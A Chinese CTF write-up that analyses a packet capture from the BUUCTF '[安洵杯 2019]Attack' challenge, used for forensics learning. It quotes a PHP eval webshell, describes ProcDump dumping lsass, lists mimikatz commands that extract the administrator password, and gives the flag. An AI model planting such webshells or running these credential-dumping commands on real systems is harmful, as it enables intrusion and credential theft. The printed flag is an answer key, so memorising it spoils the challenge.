---
title: "BUUCTF [安洵杯 2019]Attack 1"
description: "BUUCTF [安洵杯 2019]Attack 1 Writeup：打开流量包，根据题目提示，寻找攻击流量。首先，发现攻击者进行了目录扫描，在靠后位置发现上传一句话木马。"
date: 2024-12-30 08:45:00
category: "BUUCTF MISC"
categories: 
  - "CTF"
tags:
- "网络安全"
- "CTF"
- "MISC"
- "Wireshark"
- "渗透测试"
- "BUUCTF"
---

![文章题图：蓝发动漫少女，配文「刷题嘛~？一起呀」](/images/blog/blog-073f6c8f928d.webp)

**BUUCTF: [https://buuoj.cn/challenges](https://buuoj.cn/challenges)** 

---

相关阅读

- [CTF Wiki](https://ctf-wiki.org/)
- [Hello CTF](https://hello-ctf.com/HC_Start/)
- [NewStar CTF](https://ns.openctf.net/learn/)
- [安洵杯2019 官方Writeup(Web/Misc) - D0g3](https://xz.aliyun.com/t/6911?time__1311=n4%2bxnD0DgDuAG=DOzNDsA3xCTWk8DcAgBmoD&u_atoken=125653dce1d42cc643b337d1c883f99f&u_asig=0a472f9017274948088853311e0043#toc-24)
- [［安洵杯 2019］Attack （详细解析）](https://blog.csdn.net/weixin_66146598/article/details/125129282)


 ![BUUCTF 题目「［安洵杯 2019］Attack 1」页面，附件为 attachment.zip](/images/blog/blog-1b9bdd6a01a1.webp)

### 题目描述：

得到的 flag 请包上 flag{} 提交。

### 密文：

下载附件解压，得到Attack.pcap文件

 ![解压得到的 Attack.pcap 与 attachment (1).zip](/images/blog/blog-ce735aedf49c.webp)

---

### 解题思路：

1、打开流量包，根据题目提示，寻找攻击流量。首先，发现攻击者进行了目录扫描，在靠后位置发现上传一句话木马

**目录扫描** 

 ![Wireshark 包列表：出现 /admin/admin.php、update.php、/wp-admin/install.php 等扫描请求](/images/blog/blog-027cf0ff7aec.webp)

**上传一句话木马** 

 ![过滤 tcp.stream eq 819，可见 POST /upload.php 请求](/images/blog/blog-ae558a3e3f36.webp)

 ![追踪该 TCP 流：上传 config.php，内容为一句话木马 <?php @eval($_POST［'hack'］);?>](/images/blog/blog-5ce30a459cf3.webp)

往下分析，发现一组TCP流量疑似执行命令，请求流量经过base64混淆，返回流量使用ROT13加密

 ![请求流是一长串 Base64 混淆的命令](/images/blog/blog-83e5bf758d34.webp)

继续分析其他TCP流，发现目录下多出一个s3cret.zip文件。(据说，可以通过文件大小异常，推测文件中包含其他文件，使用foremost分离文件)

 ![返回流为 ROT13 加密内容，红框里可见 s3cret.zip 等文件名](/images/blog/blog-2a3a40b50872.webp)

 ![CyberChef ROT13 解码后显示 C:\phpstudy_pro\WWW 目录，其中 s3cret.zip 被红框标出](/images/blog/blog-5495194e0629.webp)

在下一组流量中，找到zip压缩包的“PK”文件头，以及一个flag.txt文件

 ![响应流中出现 PK 文件头与 flag.txt 字样（红框）](/images/blog/blog-f5889c0c0014.webp)

2、将以“50 4B 03 04”开头的zip文件数据，拿出来保存为zip文件

 ![十六进制视图：50 4B 03 04 高亮，右侧可见 flag.txt](/images/blog/blog-3b24ffa0bfab.webp)

 ![原始数据视图：同样能看到 50 4B 03 04 与 flag.txt](/images/blog/blog-fabad3f5a845.webp)

尝试解压，发现需要密码。根据压缩包hint提示，密码可能与administrator用户有关

 ![1.zip 内是 flag.txt，压缩包注释提示「这可是administrator的秘密，怎么能随便给人看呢？」](/images/blog/blog-d8ae80c188fb.webp)

继续分析流量，发现使用了procdump.exe这个工具，产生lsass.dmp文件

> Procdump工具一般用来抓取windows的lsass进程中的用户明文密码
> lsass是windows系统的一个进程，用于本地安全和登陆策略。

 ![CyberChef ROT13：ProcDump 的命令行输出，dump 出 lsass.dmp](/images/blog/blog-491238c72b06.webp)

接下来，攻击者下载了lsass.dmp文件

 ![过滤 tcp.stream eq 833，可见 GET /uploads/lsass.dmp 请求](/images/blog/blog-b217691c0f01.webp)

我们将lsass.dmp文件下载下来

 ![Wireshark 导出 HTTP 对象，lsass.dmp 大小为 34 MB](/images/blog/blog-fa5a6eac81fb.webp)

> Mimikatz 是一款功能强大的轻量级调试神器，通过它你可以提升进程权限注入进程读取进程内存，当然他最大的亮点就是他可以直接从 lsass.exe 进程中获取当前登录系统用户名的密码， lsass是微软Windows系统的安全机制它主要用于本地安全和登陆策略，通常我们在登陆系统时输入密码之后，密码便会储存在 lsass内存中，经过其 wdigest 和 tspkg 两个模块调用后，对其使用可逆的算法进行加密并存储在内存之中， 而 mimikatz 正是通过对lsass逆算获取到明文密码！也就是说只要你不重启电脑，就可以通过他获取到登陆密码，只限当前登陆系统！

使用mimikatz获得该文件中administrator的密码，得到 `W3lc0meToD0g3` 
mimikatz下载地址： [https://github.com/gentilkiwi/mimikatz/](https://github.com/gentilkiwi/mimikatz/) 

```bash
将lsass.dmp文件放到mimikatz.exe下目录
privilege::debug
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords full
```

 ![mimikatz 读取 lsass.dmp，得到 Administrator 密码 W3lc0meToD0g3（红框）](/images/blog/blog-d3e31ec04d34.webp)

3、使用密码解压压缩包，得到flag.txt文件。（flag在文件底部，向下翻翻）

 ![flag.txt 内容：D0g3{3466b11de8894198af3636c5bd1efce2}](/images/blog/blog-aa636cb4630e.webp)

### flag：

```bash
D0g3{3466b11de8894198af3636c5bd1efce2}
flag{3466b11de8894198af3636c5bd1efce2}
```